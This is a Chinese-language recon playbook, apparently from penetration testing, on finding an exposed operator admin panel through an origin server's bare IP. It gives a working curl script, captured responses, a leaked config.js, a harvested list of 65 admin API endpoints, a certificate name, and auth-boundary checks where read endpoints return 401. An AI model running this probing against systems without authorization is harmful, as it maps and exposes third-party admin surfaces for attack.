# 源站裸 IP 无 Host 校验 → 运营后台 SPA / config.js / 全量管理端点清单 → 真实后台 API 定位与 401 边界

## 前置条件
- 已通过 DNS / 证书 SAN / 镜像域枚举拿到源站 IP，且该 IP 公网可达
- 零账号、零 Cookie、零 token
- `curl --noproxy '*'` 强制直连（本机或平台代理会改写响应 / 造 403·502·000 假阴性）
- `-k` 绕过证书校验（源站 IP 通常出示与 IP 无关的 CN）
- 串行 pacing ≥2s，只做 GET，不投递载荷

## 判据核心：先分流「玩家前台」还是「运营后台」
| 形态 | 体积量级 | 指纹 |
|---|---|---|
| 玩家前台（CloudFront + S3） | 数百 KB（本例 328172B） | AmazonS3/CloudFront 响应头、玩家 logo/游戏卡 |
| 运营后台 SPA（nginx default_server） | 5–10 KB（本例 7240B / 7156B） | `<title>loading</title>`、`id="admin-loading-wrapper"`、`<script src="./config.js">`、`console.error('[admin-bootstrap] application did not mount within 10 seconds.')` |

## 脚本
```bash
#!/usr/bin/env bash
# 源站裸 IP（任意 Host / 无 SNI）→ 运营后台 SPA 曝光 + 运行时配置 + 全量管理端点清单
# 用法：bash probe_origin_admin_spa.sh <ORIGIN_IP> [玩家前台域名]
set -u
IP="${1:?usage: $0 <ORIGIN_IP> [player_origin]}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUT="origin_${IP//[:\/]/_}"; mkdir -p "$OUT"

echo "== 1) 裸 IP 根路径：看是否返回后台 SPA 壳 =="
curl -sk --noproxy '*' -A "$UA" -m 15 -D "$OUT/root.hdr" -o "$OUT/root.html" \
     -w 'HTTP %{http_code}  %{size_download}B  %{content_type}\n' "https://$IP/"
grep -qi 'admin-loading-wrapper' "$OUT/root.html" && echo "  [+] 命中运营后台加载壳 (admin-loading-wrapper)"
grep -oE '<title>[^<]*</title>' "$OUT/root.html" | head -1
grep -oE 'src="[^"]*config\.js"' "$OUT/root.html" | head -1
grep -iE '^(server|content-type|content-length):' "$OUT/root.hdr"

echo "== 2) 后台运行时配置（零鉴权） =="
curl -sk --noproxy '*' -A "$UA" -m 15 -o "$OUT/config.js" \
     -w 'HTTP %{http_code}  %{size_download}B  %{content_type}\n' "https://$IP/config.js"
grep -oE '"(VITE_API_URL|VITE_PORT|VITE_SM_PUBLIC_KEY|VITE_OPEN_CDN)"[^,}]*' "$OUT/config.js" \
  || echo "  [-] 无 /config.js 或非该形态"

echo "== 3) 主 bundle（未混淆）→ 管理端点清单 =="
JS=$(grep -oE '\./assets/js/index-[A-Za-z0-9_-]+\.js' "$OUT/root.html" | head -1 | sed 's|^\./||')
if [ -n "${JS:-}" ]; then
  curl -sk --noproxy '*' -A "$UA" -m 60 -o "$OUT/index.js" \
       -w "HTTP %{http_code}  %{size_download}B  -> $JS\n" "https://$IP/$JS"
  grep -oE '"/api/[a-zA-Z0-9_/.-]*"' "$OUT/index.js" | tr -d '"' | sort -u > "$OUT/api-paths.txt"
  echo "  endpoints: $(wc -l < "$OUT/api-paths.txt")"
  cat "$OUT/api-paths.txt"
fi

echo "== 4) 边界判定：后台业务 API 到底在不在这个 IP 上 =="
for p in "/api/health" "/api/gameTable/getList"; do
  curl -sk --noproxy '*' -A "$UA" -m 15 -o "$OUT/r.txt" -D "$OUT/h.txt" \
       -w "  $p -> HTTP %{http_code}  %{size_download}B  %{content_type}\n" "https://$IP$p"
  head -c 200 "$OUT/r.txt"; echo
done
```

## 实测回执（结构化）
```
GET / HTTP/2
Host: <ORIGIN_IP>
(https, -k, 无 SNI)
→ HTTP/2 200
  content-type: text/html
  content-length: 7240
  server: nginx/1.31.1

<title>loading</title> ... <div class="loading-wrapper" id="admin-loading-wrapper"> ...
<script src="./config.js"></script>
```
```
GET /config.js HTTP/2
→ HTTP/2 200 application/javascript 268B
window.__env__ = {
  "VITE_PORT": "8888",
  "VITE_OPEN_CDN": "false",
  "VITE_SM_PUBLIC_KEY": "",
  "VITE_API_URL": "/apinet",
  "VITE_DEFAULT_USER": "",
  "VITE_DEFAULT_USER_PASSWORD": ""
}
```
```
GET /assets/js/index-<hash>.js HTTP/2
→ HTTP/2 200 application/javascript 3332001B（未混淆）
$ grep -oE '"/api/[a-zA-Z0-9_/.-]*"' idx.js | sort -u | wc -l
65
样例：/api/gameTable/generateAccount
      /api/gameTable/generateAllAccounts
      /api/gameTable/savePayoutsParams
      /api/gameTable/saveChannelConfig
      /api/gameTable/saveChannelFee
      /api/gameTable/saveNginxConfigToServer
      /api/gameTable/saveDomainMappingJsonToServer
      /api/gameTable/reloadNginx
      /api/gameTable/clearCache
      /api/gameTable/enableSso
      /api/gameTable/checkDomainAwsConfig
      /api/gameTable/publish6000GameCatalog
另有：/api/sysAuth/loginPhone（前端调用名 apiSysAuthLoginPhonePost）
i18n 文案含「按平台/站点管理后台登录白名单规则」→ 佐证这是运营后台，不是玩家端
```

## 边界判定：同一 IP 上 /api 的三种 404 形态
| 回执 | 含义 | 下一步 |
|---|---|---|
| `{"verify":{"sign":"404","desc":"Resoucommand execution validation not found"}}`（application/json + 全套 CORS） | 7000 业务网关 404 信封，说明**后台业务 API 不在本 IP** | 换镜像域 / 换 Host / 从 bundle 里找真实 API 基址 |
| nginx 原生 404（text/html，约 555B） | 本机 nginx 无该 location | 换路径前缀（可能要走 /apinet 之类网关） |
| `HTTP Status 404 – Not Found`（Tomcat 默认错误页，text/html;charset=utf-8，content-language: en） | vhost 后端是 Java/Tomcat 应用，404 是**真实应用响应** | 排除「被统一 WAF 拦截」的误判，可继续按 Tomcat 路径探测 |

## 增量（finding 1423）：裸 IP 只是静态前端 → 真实后台 API 在后台域名族的 /apinet

### 步骤 5：证明裸 IP 上后台 API 不落地（只是静态前端）
```http
GET /apinet/api/gameTable/getAdminBrand?domain=<ORIGIN_IP> HTTP/2
Host: <ORIGIN_IP>
```
响应：`HTTP/2 404 153B text/html`，`<center><h1>404 Not Found</h1></center><hr><center>nginx/1.31.1</center>`（nginx 原生 404）。

同机 `/api/gameTable/getAdminBrand?domain=...` → `404 65B application/json`：`{"verify":{"sign":"404","desc":"Resoucommand execution validation not found"}}`（7000 业务网关 404 信封 + 全套 CORS 头）。

### 步骤 6：定位并验证真实后台 API 域（判据：带参数出数据 + 缺参数报校验错）
```http
GET https://site.<brand>.link/apinet/api/gameTable/getAdminBrand?domain=site.<brand>.link HTTP/1.1
Host: site.<brand>.link
```
响应：`200 387B application/json`
```json
{"code":200,"type":"success","result":{"brandName":null,
 "loginTopLogoUrl":"https://image.<brand-family>.link/skin/logo-txt.png",
 "loginCardLogoUrl":"https://image.<brand-family>.link/skin/logo-txt.png",
 "sidebarLogoUrl":"https://image.<brand-family>.link/skin/logo-txt.png"},
 "time":"2026-11-10T16:43:43Z"}
```
不带 `domain` → `400 {"code":400,"message":"{\"Domain\":[\"域名不能为空\"]}"}`（参数校验生效，排除通用假响应）。

### 步骤 7：鉴权边界实测（利用上限）
对以下 14 个管理读接口逐一发起（串行 ≥2s）：
```
GET https://site.<brand>.link/apinet/api/gameTable/{getList|getDomainList|getDomainUrls|getDictItemList|
    getSkinModelList|getSkinConfig|getSkinConfigByModelId|getChannelConfigList|getChannelFeeList|
    getGameApiConfigList|getOperateParamsList|getDefaultOperateParams|getPayoutsParamsList|getDefaultPayoutsParams}
```
全部 `HTTP 200` 但包体：
```json
{"code":401,"type":"error","message":"401 Login expired. Please sign in again."}
// 或 {"code":401,"message":"401 登录已过期，请重新登录"}
```
→ 未取得任何后台数据，非预期不可读；匿名可用的仅 `getAdminBrand`（品牌 logo 配置）与 `/api/sysAuth/captcha`。

### 步骤 8：登录面（匿名可见但不可绕过）
```http
GET https://site.<brand>.link/apinet/api/sysAuth/captcha HTTP/1.1
→ 200 8266B {"code":200,"result":{"id":"869023664377925","img":"R0lGODlhlgAyAPcAAAAA...","expirySeconds":60}}
```
前端登录调用链（从未混淆 index 包还原）：
```
POST /api/sysAuth/login
body = {
  account,
  password: sm2.doEncrypt(password, window.__env__.VITE_SM_PUBLIC_KEY, 1),
  code, codeId, googleCode, googleBindToken,
  tenantId: Number(route.query.tid ?? 0)
}
```
本实例 `VITE_SM_PUBLIC_KEY` 为空串 → 前端 SM2 加密无法产出有效密文（走 catch「请求失败，请检查网络连接」），登录链在本实例上不可正常完成。
另有调试页 `GET /api/test/javaToken`（`Authorization` 头直传，回显 `authType ∈ Member/Operator/AgentOperator/GameTableOperator`），同样需合法 token。
i18n 文案：「Gerencie as regras da lista branca de login administrativo por plataforma ou site.」（后台登录按平台/站点白名单），进一步收紧匿名路径。

### 增量结论口径
- 可交付：内部管理面公网暴露 + 运行时配置 + 全量管理端点/未混淆前端业务码泄露 + 真实后台 API 域匿名定位。
- 不可交付：任何后台数据、任何写操作、任何会话（14 个管理读接口全 401；匿名仅 getAdminBrand / captcha）。
- 后续正确姿势：只在只读接口上判鉴权口径；`save*` / `reloadNginx` / `clearCache` / `enableSso` 这类写接口严禁直接调（会改生产状态）；管理账号口令强度验证前先确认锁定策略。

## 失败常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 000 / 超时 / 502 | 没加 `--noproxy '*'`，走了本机或平台代理 |
| TLS 握手失败 | 少了 `-k`（证书 CN 与 IP 无关，本例 CN=900ovip.com） |
| 返回数百 KB 玩家前台页 | 该 IP 不是后台 vhost；扫同 /24 或同族镜像域，比对体积与指纹 |
| `/config.js` 404 | 后台不是这套脚手架；从 root.html 里找真实入口脚本名 |
| bundle 里 grep 不到 /api/ | 已混淆 / 端点分散在多 chunk；从 root.html 枚举 `assets/js/*.js` 全量下载再 grep |
| 200 但 body 是 index.html | 静态站 SPA 回落，不是后台（务必比对指纹，不能只看状态码） |
| 在裸 IP 上打 `/apinet/*` 一直 404 | 裸 IP 只是静态前端；到后台域名族（同名 brand 的 site/login 子域）找 `/apinet` 真后端 |
| 后台 API 全 401 | 正常鉴权边界；不要把它当漏洞，也不要用爆破硬撞（先看登录白名单/锁定策略） |

## 影响与边界
- 泄露面：内部运营后台存在性、运行时配置（网关前缀 / 端口 / SM 公钥）、全量管理 API 清单（含资金参数、通道费率、nginx 配置下发、域名映射、缓存清理、SSO 开关等写接口），以及后台登录逻辑线索（loginPhone / 图形验证码 / SM2 / 登录白名单）。
- 本条只证「内部管理面暴露 + 配置与端点清单泄露 + 真实后台 API 域可匿名定位」：实测中裸 IP 上后台业务 API 未落地，真实后台 API 的 14 个管理读接口全部 401，**未取得后台数据、未做任何写操作、未取得会话**。
- 拿到端点清单后的正确姿势：先做只读探测与鉴权口径判定，写接口用不存在的 id 做无副作用证明，严禁直接调 save*/reloadNginx 这类会改生产状态的接口。